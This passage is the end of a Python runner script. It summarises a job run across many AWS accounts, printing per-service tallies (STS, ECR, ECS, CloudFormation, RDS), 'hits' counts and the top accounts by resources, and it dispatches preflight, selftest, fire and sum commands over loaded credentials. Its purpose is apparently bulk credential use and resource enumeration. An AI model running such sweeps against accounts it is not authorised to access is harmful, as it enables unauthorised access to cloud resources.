    p = os.path.join(OUT, "FINAL.json")
    if not os.path.exists(p):
        print(json.dumps({"FINAL": "MISSING"}))
        return
    d = json.load(open(p))
    t = d.get("tallies") or {}
    keys = ["accounts", "calls", "call_cap", "elapsed_s", "sts_ok", "sts_exact",
            "ecr_ok", "ecr_res", "ecs_ok", "ecs_clusters", "cfn_ok", "cfn_stacks",
            "rds_ok", "rds_instances", "rdscl_ok", "rds_clusters",
            "hits", "pairs", "raw", "followup_calls"]
    print(json.dumps({k: t.get(k) for k in keys}, ensure_ascii=False))
    print(json.dumps({"hits_by_type": t.get("hits_by_type"),
                      "has_resources_acct": t.get("has_resources_acct")}, ensure_ascii=False))
    f = os.path.join(OUT, "art_PER_ACCT.jsonl")
    if os.path.exists(f):
        rows = [json.loads(l) for l in open(f)]
        top = sorted(rows, key=lambda r: -(r.get("resources") or 0))[:10]
        for r in top:
            print(json.dumps({"acct": r.get("acct"), "res": r.get("resources"),
                              "calls": r.get("calls"), "stopped": r.get("stopped"),
                              "ecr": (r.get("ecr") or {}).get("n") if (r.get("ecr") or {}).get("ok") else ((r.get("ecr") or {}).get("err") or {}).get("code"),
                              "ecs": (r.get("ecs") or {}).get("n") if (r.get("ecs") or {}).get("ok") else ((r.get("ecs") or {}).get("err") or {}).get("code"),
                              "cfn": (r.get("cfn") or {}).get("n") if (r.get("cfn") or {}).get("ok") else ((r.get("cfn") or {}).get("err") or {}).get("code"),
                              "rds": (r.get("rds") or {}).get("n") if (r.get("rds") or {}).get("ok") else ((r.get("rds") or {}).get("err") or {}).get("code"),
                              "rdscl": (r.get("rdscl") or {}).get("n") if (r.get("rdscl") or {}).get("ok") else ((r.get("rdscl") or {}).get("err") or {}).get("code")},
                             ensure_ascii=False))

if __name__ == "__main__":
    cmd = sys.argv[1] if len(sys.argv) > 1 else "preflight"
    if cmd == "preflight":
        by = load_creds()
        print(json.dumps({"preflight": "ok", "n": len(by), "roster": len(ROSTER)}))
    elif cmd == "selftest":
        selftest()
    elif cmd == "fire":
        fire()
    elif cmd == "sum":
        sum_out()
    else:
        raise SystemExit("usage: runner [preflight|selftest|fire|sum]")
